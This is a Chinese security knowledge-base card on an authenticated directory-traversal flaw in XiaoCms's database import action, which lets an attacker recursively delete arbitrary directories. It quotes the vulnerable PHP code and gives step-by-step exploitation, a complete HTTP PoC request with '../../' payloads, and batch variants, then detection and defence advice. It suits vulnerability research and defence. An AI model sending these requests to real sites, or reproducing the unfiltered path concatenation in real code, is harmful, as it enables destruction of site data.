---
id: web-generic-file-inclusion-xiaocms-database-import-paths-traversal-delete-dir
title: XiaoCms 后台 database import 的 paths[] 未过滤 ../：delete_dir(DATA_DIR.'bakup/'.$path.'/') 递归删除任意目录
type: scenario
domain: web
path: web/generic/file-inclusion
technique: xiaocms-database-import-paths-traversal-delete-dir
tags:
- php
- cms
- xiaocms
- arbitrary-file-delete
- path-traversal
- delete-dir
- cve-2018
cve: []
severity: medium
confidence: high
affected_versions: XiaoCms 20141229（原文引述公告写 XiaoCms 20141229 版本）
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:37:03+08:00'
  notes: 已对照原文与17张截图核对：importAction 的 paths[] 直接拼入 delete_dir($dir.$path."/") 与 @rmdir，PoC paths[]=../../ckj123 + submit=批量删 与图04/05/06一致；affected_versions 依公告截图 XiaoCms 20141229 保留；未本机复跑。
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-xiaocms-database-import-paths-traversal-delete-dir/
draft: false
kb_aliases:
- XiaoCms 任意目录删除
- XiaoCms database import paths 删除
- XiaoCms paths[] 目录穿越
- admin/index.php?c=database&a=import
- delete_dir 路径穿越删除
---

## 一句话结论

XiaoCms 后台导入备份的 `admin/index.php?c=database&a=import` 动作在处理 `submit` 时，把 POST 数组 `paths[]` 直接拼进 `delete_dir($dir . $path . '/')`（`$dir = DATA_DIR . 'bakup/'`），对 `../` 没有任何过滤；POST `paths[]=../../要删的目录` 即可用 `../../` 跳出 `data/bakup/`，递归删除站点目录下的任意目录（原文演示删除 Web 根下的测试目录 `ckj123`）。

## 原理

- **代码路径**：`admin/controller/database.php` 的 `importAction()`：
  ```php
  $dir = DATA_DIR . 'bakup' . DIRECTORY_SEPARATOR;
  ...
  if ($this->post('submit')) {
      $paths = $this->post('paths');
      if (is_array($paths)) {
          foreach ($paths as $path) {
              delete_dir($dir . $path . '/');
              @rmdir($dir . $path);
          }
      }
      $this->show_message('操作成功', 1, 'database/import');
  }
  ```
- **路径拼接无过滤**：`$path` 来自 POST 的 `paths[]` 数组，字符串直接拼接为 `DATA_DIR/bakup/<path>/` 交给 `delete_dir()`（递归删除）和 `@rmdir()`。`paths[]=../../xxx` 中 `../` 逐级向上跳到 `DATA_DIR` 之外，`../../` 即可到达站点根目录（原文 payload：`paths[]=../../ckj123`）。
- **批量删**：`paths` 是数组并 `foreach` 循环，一次请求可删除多个目录（原文提交按钮值即 `批量删`）。
- **请求方式**：必须是 POST 且带 `submit` 参数（`$this->post('submit')` 为真才进入删除分支）；原文提醒 payload 的 `paths` 参数要放在 POST 体里（`paths[]=`）。
- **影响**：可删除 Web 根下任意目录（原文先建 `ckj123` 目录验证，删除后截图确认目录消失），可造成站点数据被清空、删安装锁/配置目录等破坏或提权前的铺路。

## 触发条件

- 目标为 XiaoCms 20141229 版（原文引述的公告版本）且 `admin/controller/database.php` 的 import 逻辑与此一致。
- 攻击者需要后台管理员会话（接口位于 `admin/index.php`）；若无则会话不足，需配合弱口令/CSRF 等。
- PHP 进程对目标目录有删除权限；`delete_dir` 存在（递归删目录函数）。

## 利用步骤

1. 登录后台取得管理员 Cookie。
2. 确认站点根目录下存在目标目录（或先建一个测试目录，如 `ckj123`）。
3. 向 `admin/index.php?c=database&a=import` POST 表单：
   - `paths[]=../../ckj123`
   - `submit=批量删`
4. 看响应：`操作成功` 提示页（show_message 跳转 database/import）。
5. 访问站点目录确认目标目录已被删除。
6. 可把 `paths[]` 换成其它相对路径（多级 `../` 跳出 `data/bakup/`）或一次传多个值批量删。

## PoC

```http
POST /admin/index.php?c=database&a=import HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: <admin session>

paths%5B%5D=../../ckj123&submit=%E6%89%B9%E9%87%8F%E5%88%A0
```

对应 Burp/表单字段：

```
paths[] = ../../ckj123
submit  = 批量删
```

响应包含 `操作成功`（`<a href="/admin/index.php?c=database&a=import">如果您的浏览器没有自动跳转，请点击这里</a>`）。

## 变体与关联

- 变体：`paths[]` 可传多个（`paths[]=../../a&paths[]=../../b`）一次删多目录；`../` 层数按 `DATA_DIR/bakup/` 与目标的相对深度调整。
- 关联：其他 CMS 的任意文件删除走 `unlink`（[[web-generic-file-inclusion-eyoucms-uploadify-delupload-singlepass-dotdot-unlink]]），本卡是 `delete_dir` 递归删目录（PHP 数组参数）。
- 同批 XiaoCms 问题：上传以 GET `type` 参数当扩展名白名单（见 web/generic/file-upload 的 XiaoCms uploadify 卡）；后台无 CSRF 校验（见 web/generic/csrf 的 XiaoCms CSRF 卡）。
- 边界：需管理员会话；若 `paths` 被过滤/转成字符串或 `submit` 未带则不进分支；权限不足（`open_basedir`/只读挂载）时删除失败。

## 检测与防御

- 防御：对 `$path` 做白名单校验（只允许 `[A-Za-z0-9_-]` 的备份名），用 `realpath()` 确认删除目标仍在 `DATA_DIR.'bakup'` 内；删除操作单独加 CSRF token 与二次确认。
- 检测：`admin/index.php?c=database&a=import` 的 POST `paths[]` 中出现 `../`、绝对路径或异常目录名；`delete_dir` 递归删除日志。
- 响应：恢复被删目录备份；审计管理员账号是否被越权/CSRF 利用。
